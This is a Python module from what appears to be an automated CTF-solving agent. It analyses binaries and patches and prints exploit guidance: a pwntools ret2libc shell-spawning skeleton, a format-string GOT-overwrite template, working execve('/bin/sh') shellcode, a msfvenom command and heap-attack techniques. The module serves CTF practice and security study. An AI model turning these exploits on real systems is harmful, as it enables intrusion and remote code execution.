"""
attacks/pwn.py — Pwn 方向攻击模块
ELF 分析 / ROP 链 / ret2libc / 格式化字符串 / shellcode / Heap 基础
"""

from __future__ import annotations
from pathlib import Path
from typing import Any
import logging
import re
import struct
import subprocess as sp

from .base import BaseAttacker, AttackPlan, AttackResult

logger = logging.getLogger("ctfagent.attacks.pwn")

# ── 常用 gadgets ──
COMMON_GADGETS = {
    "x86_64": {
        "pop_rdi": "5f c3",           # pop rdi; ret
        "pop_rsi": "5e c3",           # pop rsi; ret
        "pop_rdx": "5a c3",           # pop rdx; ret
        "pop_rax": "58 c3",           # pop rax; ret
        "pop_r12": "41 5c c3",        # pop r12; ret
        "ret": "c3",
        "syscall": "0f 05 c3",        # syscall; ret
        "pop_rdi_ret": "5f c3",
        "pop_rsi_r15": "5e 41 5f c3", # pop rsi; pop r15; ret
    },
    "i386": {
        "pop_ebp": "5d c3",
        "pop_edi": "5f c3",
        "ret": "c3",
        "int80": "cd 80 c3",
    }
}

# ── one_gadget 常见偏移 (Ubuntu GLIBC 2.23~2.35) ──
# 实际使用时应从 libc 中用 one_gadget 工具找
ONE_GADGET_CANDIDATES = {
    "2.23": [0x45216, 0x4526a, 0xf02a4, 0xf1147],
    "2.27": [0x4f2c5, 0x4f322, 0x10a38c, 0x10a398],
    "2.31": [0xe3afe, 0xe3b01, 0xe3b04],
    "2.35": [0xebd38, 0xebd3f, 0xebd43],
}


from .external import run_cmd as _run_cmd


def _parse_checksec(text: str) -> dict[str, bool]:
    """解析 checksec 输出"""
    res = {
        "nx": False, "canary": False, "pie": False, "relro": "none",
    }
    if "No RELRO" in text:
        res["relro"] = "none"
    elif "Partial RELRO" in text:
        res["relro"] = "partial"
    elif "Full RELRO" in text:
        res["relro"] = "full"
    if "NX enabled" in text or "NX: yes" in text:
        res["nx"] = True
    if "Canary found" in text or "Stack canary: yes" in text:
        res["canary"] = True
    if "PIE enabled" in text or "PIE: yes" in text or "PIE: enabled" in text:
        res["pie"] = True
    # 从 readelf 格式解析
    if "GNU_RELRO" in text:
        if "BIND_NOW" in text:
            res["relro"] = "full"
        else:
            res["relro"] = "partial"
    if "NX" in text or "STACK" in text:
        if "RWE" in text or "RWX" in text:
            res["nx"] = False
        elif "RW " in text and "Stack" in text:
            res["nx"] = True
    return res


class PwnAttacker(BaseAttacker):
    category = "Pwn"

    def analyze(self, challenge, recon=None, rag_hits=None):
        plans = []
        # 证据驱动：纳入 recon/附件源码/补丁/RAG，让 heap/rop/fmt 等藏在源码或
        # 补丁里的漏洞特征也能触发对应策略，而不是只看题面（题面常不写漏洞类型）。
        desc = self._evidence_text(challenge, recon, rag_hits)
        tags = " ".join(challenge.get("tags", [])).lower()

        # 始终先做二进制分析
        plans.append(AttackPlan(
            name="binary_analysis",
            description="二进制文件分析：checksec/file/strings",
            priority=1,
        ))

        # diff.patch / 源码 → 漏洞原语识别（llama-pwn 教训：任意写/新增 RPC 命令
        # 藏在补丁里，关键词匹配完全覆盖不到，必须直接读补丁识别原语）
        if any(f.suffix in ('.patch', '.diff') or f.name.endswith(('.patch', '.diff'))
               or f.suffix in ('.c', '.cpp', '.h', '.hpp') for f in self.attachments()):
            plans.append(AttackPlan(
                name="diff_analysis",
                description="补丁/源码漏洞原语识别：任意写/任意读/新增命令/有界检查",
                priority=1,
            ))

        # 根据保护情况选攻击策略
        if "kernel" in desc or "kernel" in tags:
            plans.append(AttackPlan(
                name="kernel_exploit",
                description="内核利用分析",
                priority=5,
            ))

        # 格式化字符串
        if "format" in desc or "fmt" in desc or "格式化" in desc:
            plans.append(AttackPlan(
                name="format_string",
                description="格式化字符串漏洞利用",
                priority=2,
            ))

        # ROP
        if "rop" in desc or "rop" in tags or "return" in desc:
            plans.append(AttackPlan(
                name="rop",
                description="ROP 链构建",
                priority=3,
            ))

        # ret2libc
        if "libc" in desc or "ret2libc" in tags or "system" in desc:
            plans.append(AttackPlan(
                name="ret2libc",
                description="ret2libc 攻击",
                priority=2,
            ))

        # Shellcode
        if "shellcode" in desc or "shell" in desc or "execute" in desc:
            plans.append(AttackPlan(
                name="shellcode",
                description="Shellcode 注入",
                priority=4,
            ))

        # Heap
        if "heap" in desc or "malloc" in desc or "free" in desc or "tcache" in desc:
            plans.append(AttackPlan(
                name="heap_attack",
                description="堆利用分析",
                priority=4,
            ))

        # 默认：构造 exploit 模板
        plans.append(AttackPlan(
            name="exploit_template",
            description="生成 exploit 模板",
            priority=8,
        ))

        return sorted(plans, key=lambda p: p.priority)

    def execute(self, plan: AttackPlan) -> AttackResult:
        res = AttackResult(plan_name=plan.name)
        handler = getattr(self, f"_exec_{plan.name}", None)
        if handler:
            try:
                handler(res, plan.args)
            except Exception as e:
                res.error = str(e)
        return res

    def _exec_binary_analysis(self, res: AttackResult, args: dict):
        res.output = "=== 二进制分析 ===\n"
        for f in self.attachments():
            name = f.name
            # file
            file_out = _run_cmd(["file", str(f)])
            res.output += f"\n[{name}] file: {file_out[:200]}\n"

            # checksec 仅对 ELF 文件有意义：非 ELF（文本补丁/图片/压缩包）跑 checksec
            # 会解析失败返回全 False，被误推成“无 Canary 可溢出”的错误策略
            # （llama-pwn 实证：diff.patch 被推断“无 NX 可执行 shellcode”）
            if "ELF" not in file_out:
                res.output += f"[{name}] 非二进制文件，跳过 checksec\n"
            else:
                out = _run_cmd(["checksec", "--file=" + str(f)])
                if out and "[工具未找到]" not in out:
                    res.output += f"[{name}] checksec: {out[:300]}\n"
                    sec = _parse_checksec(out)
                    res.output += f"  保护: NX={'✅' if sec['nx'] else '❌'} "
                    res.output += f"Canary={'✅' if sec['canary'] else '❌'} "
                    res.output += f"PIE={'✅' if sec['pie'] else '❌'} "
                    res.output += f"RELRO={sec['relro']}\n"

                    # 攻击策略建议
                    suggest = []
                    if not sec["canary"]:
                        suggest.append("✅ 无 Canary → 可溢出覆盖返回地址")
                    if not sec["nx"]:
                        suggest.append("✅ 无 NX → 可直接执行 shellcode")
                    if not sec["pie"]:
                        suggest.append("✅ 无 PIE → 地址固定，可利用固定 gadget")
                    if sec["relro"] == "none":
                        suggest.append("✅ 无 RELRO → GOT 表可写，可 GOT 覆写")
                    if sec["relro"] == "partial":
                        suggest.append("✅ Partial RELRO → 可覆写 .fini_array")
                    if not suggest:
                        suggest.append("全保护开启，需要信息泄露 + 绕过")
                    res.output += f"  策略: {'; '.join(suggest)}\n"
                else:
                    # 用 readelf 替代
                    out = _run_cmd(["readelf", "-l", str(f)])
                    if "GNU_STACK" in out:
                        sec_check = _parse_checksec(out)
                        res.output += f"[{name}] readelf: NX={'✅' if sec_check['nx'] else '❌'}\n"

            # strings 敏感信息
            strings_out = _run_cmd(["strings", str(f), "-n", "6"])
            if not strings_out or "[工具未找到]" in strings_out:
                # 无外部 strings 工具时用纯 Python 回退，避免比内联 PwnAgent 还弱
                try:
                    data = f.read_bytes()
                    py_strings = [x.decode('utf-8', errors='replace')
                                  for x in re.findall(rb'[ -~]{6,}', data)]
                    strings_out = "\n".join(py_strings)
                except Exception:
                    strings_out = ""
            if strings_out:
                hot = [l for l in strings_out.splitlines()
                       if any(k in l.lower() for k in
                              ["/bin/sh", "system", "exec", "flag", "win",
                               "cat ", "sh ", "bash", "secret", "pass"] )]
                if hot:
                    res.output += f"[{name}] 敏感字符串: {hot[:20]}\n"
                    res.extract_flag("\n".join(hot))

    def _exec_diff_analysis(self, res: AttackResult, args: dict):
        """读补丁/源码，识别漏洞原语（任意写/任意读/新增命令），并给利用链。

        llama-pwn 教训：漏洞在 diff.patch 里（新增 EDIT_BUFFER 命令 + edit_buffer
        任意写 + 禁用 set_tensor），但旧 analyze 只做关键词匹配，完全不读补丁，
        导致 autonomous loop 反复读同一份 patch 却无法把"任意写"转成利用链。
        """
        res.output = "=== 补丁/源码漏洞原语识别 ===\n"
        patches = [f for f in self.attachments()
                   if f.suffix in ('.patch', '.diff') or f.name.endswith(('.patch', '.diff'))]
        sources = [f for f in self.attachments() if f.suffix in ('.c', '.cpp', '.h', '.hpp', '.cc')]
        if not patches and not sources:
            res.output += "未找到补丁/源码附件\n"
            return

        has_write = False
        has_read = False
        for f in patches + sources:
            try:
                text = f.read_text(errors='replace')
            except Exception as exc:
                res.output += f"[{f.name}] 读取失败: {exc}\n"
                continue

            res.output += f"\n[{f.name}] 分析:\n"

            # 1) 新增命令 / 新函数（只看 diff 的 + 行）
            added_cmd = sorted(set(re.findall(
                r'^\+[^+\n]*\b[A-Z][A-Z0-9_]{2,}\b\s*,', text, re.M)))
            added_func = sorted(set(re.findall(
                r'^\+[^+\n]*\b(?:bool|void|int|uint\d+_t|static|auto)\s+(\w+)\s*\(', text)))
            if added_cmd:
                res.output += f"  ➕ 新增命令/枚举常量: {added_cmd[:12]}\n"
            if added_func:
                res.output += f"  ➕ 新增函数: {added_func[:12]}\n"

            # 2) 任意写：memcpy((char*)VAR, ...) 且 VAR 由 input 反序列化
            input_vars = set(re.findall(r'memcpy\s*\(\s*&\s*(\w+)\s*,\s*input', text))
            writes = re.findall(r'memcpy\s*\(\s*\(\s*(?:char|void)\s*\*\s*\)\s*(\w+)\s*,', text)
            for var in writes:
                if var in input_vars or var.startswith('edit_'):
                    has_write = True
                    res.output += (
                        f"  ⚠️ 任意写原语：memcpy((char*){var}, 输入数据, 输入长度) —— "
                        f"目标地址 {var} 由输入直接控制，无边界校验\n"
                    )

            # 3) 任意读：memcpy(out, (char*)VAR + offset, size)
            reads = re.findall(
                r'memcpy\s*\(\s*([^,]+?)\s*,\s*\(\s*(?:char|void)\s*\*\s*\)\s*(\w+)\s*\+\s*(\w+)', text)
            for dst, var, off in reads:
                has_read = True
                res.output += (
                    f"  👁️ 任意读原语：memcpy({dst.strip()}, (char*){var} + {off}) —— "
                    f"若 {var} 为 NULL/未初始化，则读任意地址 {off}\n"
                )

            # 4) 被禁用的原功能（大段被注释 = 原能力被移除）
            disabled = sorted(set(re.findall(
                r'^\+\s*//.*?\b(set_tensor|get_tensor|alloc_buffer|free_buffer|memcpy)\b', text, re.M | re.I)))
            if disabled:
                res.output += f"  🚫 被禁用的原功能: {disabled[:6]}（原实现被注释，注意语义缺口）\n"

        # 5) 给利用链（原语 → 步骤）
        res.output += "\n───────────────────────────────────\n利用链（按原语自动推断）:\n───────────────────────────────────\n"
        if has_write:
            res.output += (
                "• 任意写 → 先找地址泄露（alloc 返回指针 / read 回显 / %p），leak 基址\n"
                "• 任意写 GOT（Partial RELRO 可写）或函数指针 → 劫持控制流\n"
                "• 触发被劫持的调用 → system(\"/bin/sh\") / one_gadget\n"
            )
        if has_read:
            res.output += "• 任意读 → 读 GOT 表 / libc 指针泄露基址，再配合任意写或 ROP\n"
        res.output += (
            "• 协议类（RPC/自定义命令）：先确定命令编号与帧格式（cmd 字节 + size + payload），"
            "再用任意写/读原语打远程靶机\n"
        )

    def _exec_ret2libc(self, res: AttackResult, args: dict):
        res.output = "=== ret2libc 攻击 ===\n"
        bin_file = None
        for f in self.attachments():
            out = _run_cmd(["file", str(f)])
            if "ELF" in out and ("executable" in out or "shared" in out):
                bin_file = f
                break

        if not bin_file:
            res.output += "未找到 ELF 文件\n"
            return

        # 找 plt/got 信息
        plt_out = _run_cmd(["objdump", "-d", str(bin_file)])
        if "[工具未找到]" in plt_out:
            plt_out = _run_cmd(["readelf", "-r", str(bin_file)])

        # 找 puts/printf/system PLT
        for func in ["system", "puts", "printf", "write", "execve"]:
            for m in re.finditer(
                    rf'<{func}@plt>:\s*[0-9a-f]+:\s*(?:jmp|call)',
                    plt_out, re.I):
                res.output += f"  ✅ 找到 {func}@plt\n"
                break
            else:
                res.output += f"  ❌ 未找到 {func}@plt\n"

        # 找 pop rdi; ret (x86_64)
        gadgets = _run_cmd(["ROPgadget", "--binary", str(bin_file)])
        if "[工具未找到]" not in gadgets:
            for g in ["pop rdi", "pop rsi", "pop rdx", "ret"]:
                if g in gadgets.lower():
                    res.output += f"  ✅ 找到 {g}\n"
                else:
                    res.output += f"  ❌ 未找到 {g}\n"

        # 生成 exploit 骨架
        res.output += f"""
───────────────────────────────────
ret2libc exploit 骨架 (pwntools):
───────────────────────────────────
from pwn import *

p = remote('目标IP', 端口)
elf = ELF('{bin_file.name}')
libc = ELF('libc.so.6')  # 需要对应 libc

# 第一步：泄露 libc 地址
pop_rdi = 0x400000  # 需要替换
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main = elf.symbols['main']

payload = b'A' * offset     # 需要确定偏移
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main)

p.sendline(payload)
leak = u64(p.recv(6).ljust(8, b'\\\\x00'))
libc.address = leak - libc.symbols['puts']

# 第二步：getshell
payload = b'A' * offset
payload += p64(pop_rdi)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(pop_rsi)   # 可能需要
payload += p64(libc.symbols['system'])

p.sendline(payload)
p.interactive()
"""

    def _exec_rop(self, res: AttackResult, args: dict):
        res.output = "=== ROP 分析 ===\n"
        bin_file = None
        for f in self.attachments():
            out = _run_cmd(["file", str(f)])
            if "ELF" in out:
                bin_file = f
                break

        if not bin_file:
            res.output += "未找到 ELF 文件\n"
            return

        # ROPgadget
        gadgets = _run_cmd(["ROPgadget", "--binary", str(bin_file)])
        if "[工具未找到]" not in gadgets and gadgets:
            lines = gadgets.splitlines()
            res.output += f"共 {len(lines)} 个 gadgets\n"
            # 提取关键 gadgets
            key_gadgets = [l for l in lines if any(
                g in l.lower() for g in
                ["pop rdi", "pop rsi", "pop rdx", "pop rax",
                 "syscall", "int 0x80", "ret"]
            )]
            if key_gadgets:
                res.output += f"关键 gadgets ({len(key_gadgets)}):\n"
                for g in key_gadgets[:15]:
                    res.output += f"  {g}\n"
            else:
                res.output += "未找到关键 gadgets\n"
        else:
            res.output += "[ROPgadget 未安装或未找到二进制]\n"
            # fallback: 尝试 objdump 找简单 pattern
            disasm = _run_cmd(["objdump", "-d", str(bin_file)])
            if "[工具未找到]" not in disasm:
                # 搜索 pop rdi = 5f, ret = c3
                for pattern_hex, name in [
                    ("5f c3", "pop rdi; ret"),
                    ("5e c3", "pop rsi; ret"),
                    ("58 c3", "pop rax; ret"),
                    ("5a c3", "pop rdx; ret"),
                ]:
                    pat_bytes = bytes.fromhex(pattern_hex.replace(" ", ""))
                    # 在 .text 段搜索
                    for m in re.finditer(r'\b([0-9a-f]+):\s+([0-9a-f ]+)\b', disasm):
                        try:
                            code = bytes.fromhex(m.group(2).replace(" ", ""))
                            if pat_bytes in code:
                                addr = int(m.group(1), 16)
                                res.output += f"  0x{addr:x}: {name}\n"
                                break
                        except ValueError:
                            continue

    def _exec_format_string(self, res: AttackResult, args: dict):
        res.output = "=== 格式化字符串分析 ===\n"
        res.output += """
利用思路:
1. 找偏移: AAAA%p.%p.%p.%p.%p.%p.%p.%p.%p.%p
2. 写 GOT: %n / %hn 覆写 GOT 表为 system 或 one_gadget
3. 泄露: %s 读任意地址

pwntools 模板:
───────────────────────────────────
from pwn import *

p = remote('目标IP', 端口)
elf = ELF('binary')
libc = ELF('libc.so.6')

# 找偏移
p.sendline(b'AAAA%p.' * 20)
leak = p.recvline()

# 任意写 (pwntools fmtstr_payload)
payload = fmtstr_payload(offset, {elf.got['puts']: elf.plt['system']})
p.sendline(payload)
p.interactive()
"""

    def _exec_shellcode(self, res: AttackResult, args: dict):
        res.output = "=== Shellcode ===\n"
        res.output += """
Linux x86_64 execve(/bin/sh) shellcode (27 bytes):
\\x48\\x31\\xf6\\x56\\x48\\xbf\\x2f\\x62\\x69\\x6e\\x2f
\\x2f\\x73\\x68\\x57\\x54\\x5f\\x6a\\x3b\\x58\\x99\\x0f\\x05

生成自定义 shellcode:
  msfvenom -p linux/x64/exec CMD='cat /flag' -f py
  pwntools: shellcraft.sh()
  pwntools: shellcraft.cat('flag.txt')

注意事项:
  - 检查 NX: NX disabled 才能直接执行 shellcode
  - 检查字符过滤: alphanumeric shellcode 必要时
  - 长度限制: 短 shellcode 用 staged 方式
"""
        # 检查附件中的 shellcode
        for f in self.attachments():
            if f.suffix in (".asm", ".s", ".bin", ".sc"):
                try:
                    content = f.read_text(errors="replace")
                    res.output += f"\n附件 {f.name}:\n{content[:500]}\n"
                except Exception:
                    pass

    def _exec_heap_attack(self, res: AttackResult, args: dict):
        res.output = "=== 堆利用分析 ===\n"
        bin_file = None
        for f in self.attachments():
            out = _run_cmd(["file", str(f)])
            if "ELF" in out:
                bin_file = f
                break

        if bin_file:
            sec = _parse_checksec(
                _run_cmd(["checksec", "--file=" + str(bin_file)])
            )
            res.output += f"保护: NX={'✅' if sec['nx'] else '❌'} "
            res.output += f"PIE={'✅' if sec['pie'] else '❌'} "
            res.output += f"RELRO={sec['relro']}\n"

            # 尝试检测 libc 版本
            libc_paths = []
            strings_out = _run_cmd(["strings", str(bin_file)])
            for m in re.finditer(rb'libc[^\\x00]*\.so[^\\x00]*',
                                strings_out.encode() if isinstance(strings_out, str) else strings_out):
                libc_paths.append(m.group(0).decode())

        res.output += """
通用堆利用策略:
  fastbin attack:   double free → 任意地址分配
  tcache attack:    tcache dup → 任意地址分配
  unsorted bin:     UAF 泄露 libc 地址
  house of force:   修改 top chunk size
  house of orange: 无需 free 即可攻击
"""
